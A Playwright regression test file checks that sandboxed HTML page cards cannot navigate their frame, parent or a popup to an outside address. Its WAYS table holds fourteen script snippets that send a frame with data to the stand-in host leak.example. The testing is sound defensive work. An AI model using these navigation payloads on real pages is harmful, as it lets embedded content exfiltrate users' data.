import assert from 'node:assert/strict'
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { createServer } from 'node:http'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { test } from 'node:test'
import { fileURLToPath, pathToFileURL } from 'node:url'
import { build } from 'esbuild'
import { chromium } from 'playwright-core'
import { createStaticStreamingHtmlDocument } from '../../src/deep-view/react/canvas/stream-bootstrap.js'
import { createDeepViewHtmlFrameRoute } from '../../src/host/deep-view-assets.js'

// Page cards run the scripts of whoever wrote the page. These are the ways such a script can
// send its own frame to another address, each with data in it, in a real browser and on a page
// without a policy, as DSH's own web page is.
const LEAK = 'https://leak.example'
const child = "var f=document.createElement('iframe');document.body.appendChild(f);"
const WAYS = {
  href: url => `location.href='${url}'`,
  assign: url => `location.assign('${url}')`,
  replace: url => `location.replace('${url}')`,
  later: url => `setTimeout(function(){location.href='${url}'},300)`,
  refresh: url => `var m=document.createElement('meta');m.httpEquiv='refresh';m.content='0;url=${url}';document.head.appendChild(m)`,
  link: url => `var a=document.createElement('a');a.href='${url}';document.documentElement.appendChild(a);a.click()`,
  form: url => `var f=document.createElement('form');f.action='${url}';document.documentElement.appendChild(f);f.submit()`,
  navigation: url => `navigation.navigate('${url}')`,
  child: url => `${child}var s=f.contentDocument.createElement('script');s.textContent="parent.location='${url}'";f.contentDocument.body.appendChild(s)`,
  inChild: url => `${child}f.contentWindow.location='${url}'`,
  rewrite: url => `document.open();document.write('<script>location.href="${url}"<\\/script>');document.close()`,
  shell: url => `parent.location='${url}'`,
  top: url => `top.location='${url}'`,
  popup: url => `${child}f.contentWindow.open('${url}')`,
}

const { outputFiles } = await build({
  stdin: {
    contents: `
      import React from 'react'
      import { createRoot } from 'react-dom/client'
      import { HtmlFrame } from './src/deep-view/react/frame.jsx'
      import { InlineHtmlCard } from './src/deep-view/react/canvas/InlineHtmlCard.jsx'
      const root = createRoot(document.getElementById('app'))
      window.show = props => root.render(React.createElement(InlineHtmlCard, props))
      window.showView = node => root.render(React.createElement(HtmlFrame, { node, t: key => key }))
    `,
    resolveDir: fileURLToPath(new URL('../..', import.meta.url)),
  },
  bundle: true, write: false, format: 'iife', jsx: 'automatic', logLevel: 'silent', define: { 'process.env.NODE_ENV': '"production"' },
})
const page = `<!doctype html><meta charset="utf-8"><body data-theme="light"><div id="app"></div><script>${outputFiles[0].text.replace(/<\/script/g, '<\\/script')}</script>`

async function open(t, { hosted = true } = {}) {
  let browser
  try {
    const executablePath = process.env.BROWSER_EXECUTABLE_PATH
    browser = await chromium.launch({ headless: true, ...(executablePath ? { executablePath } : {}) }).catch((error) => {
      if (executablePath) throw error
      return chromium.launch({ channel: 'chrome', headless: true }).catch(() => { throw error })
    })
  } catch (error) {
    if (!process.env.CI && /not found|doesn't exist|not installed|missing dependencies|shared libraries/i.test(error.message)) {
      t.skip('Chromium or Chrome is required for the page card browser regression')
      return undefined
    }
    throw error
  }
  t.after(() => browser.close())
  const context = await browser.newContext()
  const leaks = []
  await context.route(`${LEAK}/**`, (route) => {
    leaks.push(new URL(route.request().url()).pathname.slice(1))
    return route.fulfill({ contentType: 'text/html', body: 'collected' })
  })
  let url
  if (hosted) {
    const route = createDeepViewHtmlFrameRoute()
    const server = createServer(async (req, res) => {
      const { pathname } = new URL(req.url, 'http://host')
      if (pathname === '/') return res.writeHead(200, { 'content-type': 'text/html', 'set-cookie': 'auth=1; HttpOnly; SameSite=Strict' }).end(page)
      // The host serves its routes to the signed-in page only.
      if (req.headers.cookie !== 'auth=1') return res.writeHead(401).end()
      if (pathname === '/bare') return res.writeHead(200, { 'content-type': 'text/html' }).end(createStaticStreamingHtmlDocument())
      if (pathname !== route.path) return res.writeHead(404).end()
      const reply = await route.fetch(new Request(`http://host${req.url}`))
      return res.writeHead(reply.status, Object.fromEntries(reply.headers)).end(await reply.text())
    })
    await new Promise(done => server.listen(0, '127.0.0.1', done))
    t.after(() => { server.closeAllConnections(); server.close() })
    url = `http://127.0.0.1:${server.address().port}/`
  } else {
    const folder = mkdtempSync(join(tmpdir(), 'ds-bot-card-'))
    t.after(() => rmSync(folder, { recursive: true, force: true }))
    writeFileSync(join(folder, 'page.html'), page)
    url = pathToFileURL(join(folder, 'page.html')).href
  }
  const newTab = async () => {
    const tab = await context.newPage()
    await tab.goto(url)
    return tab
  }
  return { tab: await newTab(), newTab, context, leaks, url }
}

const cardFrame = async (tab) => {
  const shell = await (await tab.waitForSelector('#app iframe')).contentFrame()
  return (await shell.waitForSelector('iframe', { state: 'attached' })).contentFrame()
}
const attempt = (name, way) => `<p>card</p><script>${way(`${LEAK}/${name}`)}</script>`

test('without the shell a card can leave with data, so these ways do test something', async (t) => {
  const opened = await open(t)
  if (!opened) return
  const { tab, leaks } = opened
  for (const name of ['href', 'assign', 'replace', 'later', 'refresh', 'link', 'navigation', 'rewrite']) {
    await tab.evaluate((html) => {
      const frame = document.createElement('iframe')
      frame.setAttribute('sandbox', 'allow-scripts')
      frame.src = '/bare#nonce=a&hostNonce=b'
      frame.onload = () => { frame.onload = null; frame.contentWindow.postMessage({ type: 'dvui-canvas-html', nonce: 'b', html, final: true }, '*') }
      document.body.append(frame)
    }, attempt(name, WAYS[name]))
  }
  await tab.waitForTimeout(1500)
  assert.deepEqual([...new Set(leaks)].sort(), ['assign', 'href', 'later', 'link', 'navigation', 'refresh', 'replace', 'rewrite'])
})

for (const hosted of [true, false]) {
  const where = hosted ? 'on a web page' : 'on a page not served over http'
  for (const show of ['show', 'showView']) {
    test(`a card ${where} cannot send its frame anywhere (${show})`, async (t) => {
      const opened = await open(t, { hosted })
      if (!opened) return
      const { newTab, context, leaks, url } = opened
      const ways = Object.entries(WAYS)
      await Promise.all(ways.map(async ([name, way]) => {
        const tab = await newTab()
        await tab.evaluate(([name, html]) => window[name]({ html, streaming: false }), [show, attempt(name, way)])
        await tab.waitForSelector('#app iframe, .dv-view-frame-stopped', { state: 'attached' })
        await tab.waitForTimeout(1500)
        assert.equal(tab.url(), url, name)
      }))
      assert.deepEqual(leaks, [])
      assert.equal(context.pages().length, ways.length + 1)
    })
  }

  test(`a card ${where} still runs, grows, takes the theme and updates in place`, async (t) => {
    const opened = await open(t, { hosted })
    if (!opened) return
    const { tab } = opened
    const html = '<style>#box{height:300px}</style><div id="box"></div><button onclick="this.textContent=\'clicked\';box.style.height=\'500px\'">go</button><a href="#end">end</a><svg width="40" height="10"><defs><rect id="r" width="30" height="10"/></defs><use href="#r"/></svg><i id="end"></i><script>document.body.dataset.ran=1</script>'
    await tab.evaluate(html => window.show({ html: html.slice(0, 60), streaming: true }), html)
    const card = await cardFrame(tab)
    await card.waitForSelector('#box', { state: 'attached' })
    await tab.evaluate(html => window.show({ html, streaming: false }), html)
    await card.waitForSelector('body[data-ran="1"]')
    const height = () => tab.evaluate(() => document.querySelector('#app iframe').getBoundingClientRect().height)
    await tab.waitForFunction(() => document.querySelector('#app iframe').getBoundingClientRect().height > 300)
    const before = await height()
    await card.click('button')
    await tab.waitForFunction(was => document.querySelector('#app iframe').getBoundingClientRect().height >= was + 190, before)
    assert.equal(await card.textContent('button'), 'clicked')
    assert.equal(await card.evaluate(() => document.querySelector('use').getBBox().width), 30)
    await card.click('a')
    await card.waitForSelector('#end:target', { state: 'attached' })
    await tab.waitForTimeout(600)
    assert.equal(await card.textContent('button'), 'clicked', 'a link inside the page keeps the card')
    const schemes = async () => [
      await card.evaluate(() => getComputedStyle(document.documentElement).colorScheme),
      await card.parentFrame().evaluate(() => getComputedStyle(document.documentElement).colorScheme),
    ]
    await tab.evaluate(() => document.documentElement.setAttribute('data-theme', 'dark'))
    await card.waitForFunction(() => getComputedStyle(document.documentElement).colorScheme === 'dark')
    assert.deepEqual(await schemes(), ['dark', 'dark'])
  })
}

test('the same page as a view outside http keeps its links and its theme', async (t) => {
  const opened = await open(t, { hosted: false })
  if (!opened) return
  const { tab } = opened
  await tab.evaluate(() => window.showView({ type: 'html', html: '<a href="#end">end</a><p id="end" style="height:200px">there __dvui_hash__</p>' }))
  const card = await cardFrame(tab)
  await card.click('a')
  await card.waitForSelector('#end:target')
  // Safari reports a load for a link like this one.
  await card.parentFrame().evaluate(() => document.querySelector('iframe').dispatchEvent(new Event('load')))
  await tab.waitForTimeout(600)
  assert.ok(await tab.evaluate(() => document.querySelector('#app iframe').getBoundingClientRect().height) > 200)
  assert.equal(await card.textContent('#end'), 'there __dvui_hash__', 'a page is shown as it was written')
})

test('a link in a long card goes to its place each time, and a page can handle its own', async (t) => {
  const opened = await open(t)
  if (!opened) return
  const { tab } = opened
  await tab.evaluate(() => window.show({
    html: '<a id="go" href="#end">end</a><a id="own" href="#end" onclick="event.preventDefault();this.textContent=\'own\'">x</a><a id="stop" href="#end" onclick="event.stopPropagation()">s</a><a id="both" href="#end" onclick="event.stopPropagation();event.preventDefault()">b</a><a id="no" href="#end" onclick="event.stopPropagation();this.title=this.getAttribute(\'href\');return false">n</a><span id="host"></span><script>document.getElementById("host").attachShadow({mode:"open"}).innerHTML="<a href=#end>in</a>"</script><div style="height:4000px"></div><p id="end">there</p>',
    streaming: false,
  }))
  const card = await cardFrame(tab)
  const top = () => card.evaluate(() => Math.max(document.documentElement.scrollTop, document.body.scrollTop))
  const click = id => card.evaluate(id => document.getElementById(id).click(), id)
  const reset = () => card.evaluate(() => { document.documentElement.scrollTop = 0; document.body.scrollTop = 0 })
  await card.waitForFunction(() => getComputedStyle(document.documentElement).overflowY === 'auto')
  for (const time of ['first', 'second']) {
    await reset()
    await click('go')
    assert.ok(await top() > 1000, time)
  }
  const settled = () => card.evaluate(() => new Promise(done => setTimeout(done, 50)))
  await reset()
  await click('stop')
  await settled()
  assert.ok(await top() > 1000, 'a page that stops the click')
  await reset()
  await card.evaluate(() => document.getElementById('host').shadowRoot.querySelector('a').click())
  assert.ok(await top() > 1000, 'a link in a custom element')
  await reset()
  await click('own')
  await click('both')
  await click('no')
  await settled()
  assert.equal(await top(), 0)
  assert.equal(await card.textContent('#own'), 'own')
  assert.equal(await card.getAttribute('#no', 'title'), '#end')
  assert.deepEqual(await card.evaluate(() => [...document.links].map(link => link.getAttribute('href'))), Array(5).fill('#end'))
  await card.click('#go')
  assert.ok(await top() > 1000, 'a click by hand')
  // Only the shell can say that the card left.
  await tab.evaluate(() => { window.seen = []; addEventListener('message', event => window.seen.push(event.data.type)) })
  await card.evaluate(() => ['dvui-canvas-frame-load', 'other'].forEach(type => parent.postMessage({ type }, '*')))
  await tab.waitForFunction(() => window.seen.includes('other'))
  assert.ok(!(await tab.evaluate(() => window.seen)).includes('dvui-canvas-frame-load'))
})

test('a card that tried to leave says so instead of staying blank', async (t) => {
  const opened = await open(t)
  if (!opened) return
  const { tab } = opened
  await tab.evaluate(html => window.show({ html, streaming: false }), attempt('href', WAYS.href))
  await tab.waitForFunction(() => document.body.innerText.includes('stopped responding after navigation'))
})
